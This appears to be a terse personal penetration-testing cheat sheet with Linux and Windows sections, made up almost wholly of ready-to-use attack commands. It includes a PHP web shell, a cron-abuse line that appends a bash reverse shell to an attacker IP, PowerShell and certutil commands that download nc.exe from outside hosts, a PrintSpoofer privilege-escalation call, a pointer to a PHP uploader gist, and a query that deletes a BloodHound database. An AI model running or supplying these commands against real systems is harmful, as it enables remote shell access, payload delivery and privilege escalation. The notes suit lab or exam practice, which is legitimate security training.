

# lin

# shellupgrade :
python -c "import pty;pty.spawn('/bin/bash')"

echo '<?php system($_GET["cmd"]); ?>' > shell.txt
python3 -m http.server 80

# cron abuse - 
echo 'sh -i >& /dev/tcp/$KaliIP/4444 0>&1' >> log-backup.sh


---
# win

powershell -c "wget http://10.10.16.97:8000/nc.exe -OutFile C:\Windows\Temp\nc.exe"
certutil -urlcache -f http://192.168.45.245/nc.exe nc.exe

direct rev shell didnt wprk
https://gist.github.com/BababaBlue/71d85a7182993f6b4728c5d6a77e669f
User php file uploader and use Ivan SIncek shell

PrintSpoofer.exe -i -c "cmd /c cmd.exe"

## bh clear, :7474
MATCH (n) DETACH DELETE n;